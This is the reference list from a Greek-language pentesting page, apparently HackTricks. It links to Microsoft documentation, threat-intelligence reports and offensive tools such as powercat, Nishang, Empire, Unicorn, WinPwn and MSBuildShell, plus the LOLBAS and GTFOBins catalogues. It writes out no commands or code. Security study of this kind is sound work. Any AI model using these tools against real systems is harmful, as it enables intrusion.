- [10] [wmic.xsl – Παράδειγμα φύλλου στυλ XSL του WMIC (gist του Arno0x)](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [Διακριτικά πρόσβασης – Εφαρμογές Win32 (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Sudo για Windows (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
- [15] [sbd | Εργαλεία Kali Linux](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [Επιλογές μεταγλωττιστή – κανόνες χαρακτηριστικών γλώσσας (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [Επιλογές μεταγλωττιστή – επιλογές εξόδου (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Invoke-WebRequest (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [Invoke-Expression (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire (αρχειοθετημένο αποθετήριο)](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Empire Wiki](https://bc-security.gitbook.io/empire-wiki/)
- [27] [multi_generate_agent | Wiki του Empire](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 - Η εκστρατεία Blinder Tunnel στοχεύει υποδομές του Ιράκ](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [29] [Microsoft Learn - Στοιχείο UsingTask (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/usingtask-element-msbuild?view=visualstudio)
- [30] [Microsoft Learn - Σύνταξη εργασιών για το MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/task-writing?view=visualstudio)
- [31] [Netskope Threat Labs - Μέσα στη νέα αλυσίδα του PavinLoader](https://threatlabs.netskope.com/blog/2026/11/inside-pavinloader)

{{#include ../../banners/hacktricks-training.md}}
